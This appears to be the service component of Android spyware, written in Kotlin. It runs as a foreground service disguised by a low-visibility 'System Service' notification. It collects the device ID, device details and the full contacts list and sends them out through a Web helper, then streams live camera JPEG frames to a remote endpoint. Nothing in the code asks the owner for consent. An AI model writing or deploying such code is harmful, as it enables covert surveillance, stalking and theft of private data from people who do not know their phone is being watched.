package com.sys.checkup

import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.provider.Settings
import androidx.core.app.NotificationCompat
import org.json.JSONObject

class Svc : Service() {

    private var cam: Cam? = null

    private val id: String by lazy {
        Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
    }

    override fun onBind(i: Intent?): IBinder? = null

    override fun onStartCommand(i: Intent?, f: Int, s: Int): Int {
        val n = NotificationCompat.Builder(this, channel())
            .setContentTitle("System Service")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setOngoing(true)
            .build()

        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(1, n,
                ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA or
                ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        } else {
            startForeground(1, n)
        }

        if (cam != null) return START_STICKY

        App.ctx = applicationContext
        Web.info(id, JSONObject()
            .put("device", Grab.device(this))
            .put("contacts", Grab.contacts(this)))

        cam = Cam(this) { jpg -> Web.frame(id, jpg) }.also { it.start(true) }

        return START_STICKY
    }

    private fun channel(): String {
        if (Build.VERSION.SDK_INT >= 26) {
            getSystemService(NotificationManager::class.java)
                .createNotificationChannel(
                    NotificationChannel("s", "cam", NotificationManager.IMPORTANCE_MIN))
        }
        return "s"
    }

    override fun onDestroy() {
        cam?.stop()
        cam = null
        super.onDestroy()
    }
}
